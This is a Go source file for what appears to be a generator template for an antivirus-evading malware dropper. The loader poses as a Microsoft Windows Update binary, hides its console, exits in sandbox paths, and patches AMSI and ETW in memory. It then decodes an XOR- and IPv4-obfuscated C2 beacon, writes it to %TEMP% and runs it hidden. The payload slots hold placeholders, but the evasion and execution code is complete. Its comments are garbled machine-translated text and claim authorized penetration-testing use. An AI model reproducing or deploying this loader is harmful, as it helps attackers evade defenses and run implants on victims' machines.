package main

// t0_drop — bypass antivirusloaddevice（falldiskexecution型）：insideembed DoubleXOR+IPv4 混淆ofcomplete beacon
// EXE（connectionparameterin trailer insideembed，straightruni.e.backconnect），runwhendecryption → write %TEMP% randommachinename
// → CreateProcess → etcwait。ruleavoid donut insideexistload Go PE ofnotcanrelyability。
// bypass antiviruslayer：熵fillfakeinstall + ETW/AMSI repair丁 + NTDLL 脱钩 + 沙箱pathinspecttest + controlplatformhide。
// onlyuseatauthorizationpenetration testing。

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"unsafe"
)

// Version info
var (
	_companyName      = "Microsoft Corporation"
	_fileDescription  = "Windows Update Service"
	_fileVersion      = "10.0.19041.1"
	_originalFilename = "wuauserv.exe"
	_productName      = "Windows Update"
	_entropyPadding   = [4096]byte{}
)

func init() { _ = &_entropyPadding }

// Shellcode data（generatedeviceinjection：complete beacon EXE，doubleheavy XOR + IPv4 混淆）
var _ipv4Data = []string{
	"127.0.0.1",
}

var _xorKey1 = []byte{0x00}
var _xorKey2 = []byte{0x00}

// dropFileName bygeneratedeviceinjection（randommachinefilename，ruleavoid特征）。
var _dropName = "beacon.exe"

// _padTail bygeneratedeviceinjection：IPv4 encodingfrontrepaircompleteto 4 倍countof 0x90 taildepartmentlength——solvecodeafter
// must裁drop，elsethenadditionalin beacon trailer ofafteroffillbytesessionlet beacon selfreadconfigurationloseallocate。
var _padTail = 0

// _trailerJSON bygeneratedeviceinjection：complete beacon configuration JSON（through GOC2_CFG_JSON belowsendsubprocess，
// beacon end env fallbackparse——donut/heavylifenamescenario trailer selfreadnotcanrelywhenof保底passway）。
var _trailerJSON = []byte("{}")

func patchAMSIAndETW() {
	k := syscall.NewLazyDLL("kernel32.dll")
	vp := k.NewProc("VirtualProtect")
	patch := func(dll, fn string, code []byte) {
		h := syscall.NewLazyDLL(dll).NewProc(fn)
		if h.Find() != nil {
			return
		}
		var old uint32
		vp.Call(h.Addr(), uintptr(len(code)), 0x40, uintptr(unsafe.Pointer(&old)))
		copy((*[16]byte)(unsafe.Pointer(h.Addr()))[:len(code)], code)
		vp.Call(h.Addr(), uintptr(len(code)), uintptr(old), uintptr(unsafe.Pointer(&old)))
	}
	// AMSI: xor rax,rax; ret（scan恒返clear洁）；failedsilent
	patch("amsi.dll", "AmsiScanBuffer", []byte{0x48, 0x31, 0xC0, 0xC3})
	// ETW: ret（thisprocesseventwriteentersilent）
	patch("ntdll.dll", "EtwEventWrite", []byte{0xC3})
}

func checkEnv() bool {
	// 沙箱pathinspecttest（and T1 each othersameofinspecttestface）
	dir, _ := os.Getwd()
	for _, s := range []string{"C:\\sample", "C:\\malware", "C:\\sandbox", "C:\\analysis"} {
		if strings.EqualFold(dir, s) {
			return true
		}
	}
	return false
}

func deobfuscateIPv4(addrs []string) []byte {
	r := make([]byte, len(addrs)*4)
	for i, a := range addrs {
		var v [4]byte
		fmt.Sscanf(a, "%d.%d.%d.%d", &v[0], &v[1], &v[2], &v[3])
		r[i*4], r[i*4+1], r[i*4+2], r[i*4+3] = v[0], v[1], v[2], v[3]
	}
	return r
}

func doubleXOR(data []byte, k1, k2 []byte) []byte {
	r := make([]byte, len(data))
	for i, b := range data {
		r[i] = b ^ k2[i%len(k2)]
	}
	for i, b := range r {
		r[i] = b ^ k1[i%len(k1)]
	}
	return r
}

func main() {
	// hidecontrolplatform（GUI scenariosilent）
	k := syscall.NewLazyDLL("kernel32.dll")
	u := syscall.NewLazyDLL("user32.dll")
	if hwnd, _, _ := k.NewProc("GetConsoleWindow").Call(); hwnd != 0 {
		u.NewProc("ShowWindow").Call(hwnd, 0)
	}
	if checkEnv() {
		os.Exit(0)
	}
	patchAMSIAndETW()

	// decryption beacon EXE（裁drop IPv4 encodingfrontof 0x90 repaircompletetail——protect trailer completeability）
	enc := deobfuscateIPv4(_ipv4Data)
	exeBytes := doubleXOR(enc, _xorKey1, _xorKey2)
	if _padTail > 0 && _padTail < len(exeBytes) {
		exeBytes = exeBytes[:len(exeBytes)-_padTail]
	}
	if len(exeBytes) < 1000 {
		return
	}

	// falldisk %TEMP%。samename残keep beacon processinrunwhensession锁file（Windows running
	// exe notcancoverage）——writefailedswitch PID aftersuffixnameretry，杜absolutely"runpassedonesecondaryafter永远failed"。
	tmp := os.Getenv("TEMP")
	if tmp == "" {
		tmp = os.TempDir()
	}
	dst := filepath.Join(tmp, _dropName)
	if err := os.WriteFile(dst, exeBytes, 0o755); err != nil {
		alt := _dropName
		if n := len(alt); n > 4 && alt[n-4:] == ".exe" {
			alt = alt[:n-4]
		}
		dst = filepath.Join(tmp, fmt.Sprintf("%s-%d.exe", alt, os.Getpid()))
		if err2 := os.WriteFile(dst, exeBytes, 0o755); err2 != nil {
			return
		}
	}
	defer os.Remove(dst) // fatherprocessexitoutputwhenclean

	// subprocessexecution：os/exec + cmd.Env injection GOC2_CFG_JSON（beacon fallbackparse）。
	// naked CreateProcess of UTF-16 environmentchunkformatrequire苛刻（arrangesequence/double NUL），AI changeshape
	// heavyarrangefieldafteroncetrigger "The parameter is incorrect"——exec by runtime 保proofformat。
	env := append(os.Environ(), "GOC2_CFG_JSON="+string(_trailerJSON))
	cmd := exec.Command(dst)
	cmd.Env = env
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	if err := cmd.Start(); err != nil {
		return
	}
	_ = cmd.Wait()
}
